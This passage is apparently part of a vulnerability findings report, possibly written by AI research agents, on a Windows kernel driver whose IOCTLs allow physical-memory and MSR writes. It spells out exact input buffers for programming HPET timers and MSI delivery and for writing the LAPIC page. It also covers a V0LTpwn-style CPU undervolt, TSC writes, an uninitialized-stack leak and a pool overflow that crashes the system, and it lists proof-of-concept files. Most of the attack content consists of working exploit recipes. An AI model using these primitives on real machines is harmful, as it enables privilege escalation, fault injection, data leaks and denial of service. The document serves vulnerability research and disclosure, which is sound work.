   - +0xF0 = T0_CFG (`0x4004` = FSB_EN bit14 | INT_ENABLE bit2, or `0x4` etc.)
   - +0xF8 = T0_CMP (target counter, e.g. main+0x1000)
   - +0x100 = T0_FSB (`0xFEE00000_00000041` = MSI addr 0xFEE00000, data
     vector 0x41; for APIC ID d: `0xFEE00000|(d<<12)` in high dword; for
     NMI: data delivery mode <<8 = 0x400, INIT 0x500, SMI 0x200)
   in = `{ u32 0xFED00010, u32 0x108, payload[0x108] }`, inlen=0x110, outlen=4.
   Readback via 0x2460(size=0x120); restore with previous 0x108 bytes.
   To avoid firing against the old comparator, first write T0_CFG with
   INT_ENABLE cleared, then write comparator/FSB, then write T0_CFG enabled;
   or pick comparator far in the future.
   On QEMU default (no FSB capability) use IRQ route bits13:9 and IOAPIC.

6. **0x2464 1 MB span write to LAPIC page**
   `in = { u32 0xFED00010, u32 0x101000, data[0x101000] }`; LAPIC base is at
   payload offset 0xFFFF0 (rel to 0xFED00010), SVR at +0xFFFF0+0xF0. Emulator
   updated SVR/TPR at 0xFEE000F0/FEE00080. On real hardware this also writes
   the reserved/PCH hole; prefer 0x248C+0x201C for precise LAPIC register
   writes (cached PA=0xFEE00000, size 0xC00) if you have 0x248C.

7. **Voltage/P-state (V0LTpwn) via MSRs**
   - 0x2430 MSR 0x150: in = `u32 0x150; u64 0x80000011E0000000` (-250 mV),
     inlen=12, outlen=4 (filter accepts cmd 0x11/b5=0/b6=0/b7=0x80).
   - 0x2430 MSR 0x1AA: in = `u32 0x1AA; u64 orig|1`.
   - 0x2440 MSR 0x199: in = `u32 0x199; u64 cpu_mask=~0; u64 clear=~0;
     u64 (0x1B<<8)`.
   - Restore saved values after.

8. **TSC write**
   0x2430 with `in={u32 0x10; u64 new_tsc}`; or 0x2440 with CPU mask to
   write selected CPUs.

9. **0x2440 uninit stack MSR write**
   Choose an allowed MSR that faults on the target CPU (e.g., unsupported
   model-specific MSR), call 0x2440 with `clear_mask != ~0` (e.g., 0xFF). The
   DPC's RDMSR failure writes an uninitialized stack qword to the MSR; read it
   back via 0x2420/0x2444 to leak stack data.

---

## 4. Dynamic proof vs static reasoning

**Emulator (Unicorn) — proven against real driver bytes**
(`.venv/bin/python hpet_46xx_tests.py`, full log in `emulator_proof.txt`):
- Exact 12-entry 0x2460 whitelist and 4-entry 0x2464 whitelist; statuses
  0x00000000 / 0xC0000022; map base/len/cache=1.
- Length gates and return statuses (0xC0000023, 0xC0000001, 0xC0000002).
- 0x2460 SystemBuffer overflow: `sysalloc=8,size=0x1000` copies 4088 bytes past
  the 8-byte buffer; SystemBuffer[0:0x1000] equals mapped HPET/MMIO bytes.
- 0x2460 `outlen=size=0x101000` read returns LAPIC page data (version 0x14000500
  and SVR 0x1ff in our model).
- 0x2464 allocation sizes: n=0→9, n=1→9, n=2→10, n=8→16, n+12 second alloc;
  statuses for n=0 (`0xC0000002`), short input, success.
- 0x2464 0x108-byte write programs HPET GEN_CONF/MAIN_CNT/T0_CFG/T0_CMP/
  T0_FSB and readback matches.
- 0x2464 0x101000-byte write spans to LAPIC page (SVR/TPR updated).
- QEMU-like HPET write masks: 0x248C+0x201C and 0x2464-only priming produce
  controlled MAIN_CNT/T0_CMP/T0_FSB/... qwords in the 0x2460 overflow.
- Allow-list: 46/46 exact entries accepted; test indices rejected.
- 0x150 filter: predicate matches driver for 6,144 tuples; 0x2430 rejects cmd
  0x00 and accepts cmd 0x11 undervolt; 0x2424 and 0x2440 bypass for cmd 0x00;
  0x2440 respects CPU mask (2 writes for mask 3, 1 write for mask 2).
- 0x2424 RMW formula verified (`value | (old & ~mask)`).
- 0x2430 MSR 0x10 writes TSC value.
- 0x2440 RMW with faulting RDMSR writes uninitialized stack 0xCC qword.

**Static / disassembly-proven (not dynamic):**
- 0x2464 `n >= 0xFFFFFFF8` ⇒ alloc1 = n+8 ≥ 2^32 > 32-bit InputBufferLength ⇒
  always 0xC0000023; `n=0xFFFFFFF7` needs ~4GB input.
- MmCached (CacheType=1) vs MmNonCached (0) from disassembly (`r8d` before
  `MmMapIoSpace` calls).
- The 4KB-strided phantom HPET page mapping/table layout; real HPET 0x400
  aperture and timer offsets.

**QEMU WinPE probe (`probe.exe` injected into the WinPE WIM as
`X:\ioc\probe.exe`; ISO rebuilt as `hpet_probe_crlf.iso`; see `probe.c`,
`startnet_probe_crlf.cmd`):**
- The probe reads all 12 whitelisted bases (8 bytes each), dumps the 0x400 HPET
  page, performs the 0x101000-byte read to expose LAPIC, programs/restores
  HPET timer0 cfg/comparator/FSB via 0x2464, tests the three phantom write
  bases (0xFED01010/2010/3010), and finally does the 0x100014-byte span write
  through the LAPIC ID register.
- Run status: the first QEMU TCG run (300 s timeout) did not reach startnet
  because the initial `startnet.cmd` was LF-only; a corrected CRLF ISO was
  rebuilt and a second run launched. Host load average exceeded 250 (many
  parallel QEMU TCG instances), so the second run was still booting when this
  session closed; logs in `qemu_probe_crlf.log` and the run FAT disk. The
  pre-existing package evidence already has a real WinPE 0x2460 overflow BSOD
  and a real 0x2464 HPET GEN_CONF write/readback/restore; the emulator results
  above are the deterministic driver-level proof for the new findings.
- Independent dynamic corroboration relayed during this session (from
  exception-filter-bugs, QEMU WinPE with `-cpu max` and `-cpu max,x2apic=off`):
  0x2460 with Size=0x100000 and OutLen=8 produced Bugcheck **0x50
  PAGE_FAULT_IN_NONPAGED_AREA** (not 0x1E), and the 0x2440 uninitialized-stack
  WRMSR bug was observed dynamically. This is consistent with §2.2: an 8-byte
  SystemBuffer overflow of 1 MB corrupts subsequent nonpaged-pool data and
  faults; using OutLen=Size (our recipe) avoids the overflow.


## Artifacts in this directory

- `findings.md` — this report
- `hpet_46xx_tests.py` — extended Unicorn tests (all cases above)
- `emulator_proof.txt` — full emulator output
- `ioc_emu_local.py` — local copy of `ioc_emu.py` with QEMU-like HPET register
  model and persistent physical-MMIO state
- `poc_recipes.py`, `poc_recipes_output.txt` — exact wire-buffer builders and
  sample byte sequences/values
- `probe.c`, `probe.exe` — WinPE probe for 0x2460/0x2464/HPET/LAPIC
- `startnet_probe_crlf.cmd`, `hpet_probe_crlf.iso`, `qemu_probe_crlf.log` —
  CRLF WinPE ISO and QEMU run logs
- `v0ltpwn.txt` — V0LTpwn paper text used for OC-mailbox encoding references
- `qemu_hpet.c`, `qemu_hpet.h`, `linux_hpet.h`, `msr-index.h` — reference sources

Note (cross-agent): race-unknown1b8 reported a related cross-IOCTL TOCTOU in
which a concurrent small-SystemBuffer 0x2460 overflow can hit a live 0x2464
pool block (v68[1] size / v71[0] physical address) between allocation and
IocWritePhysicalRange; it is complementary to the primitives above.
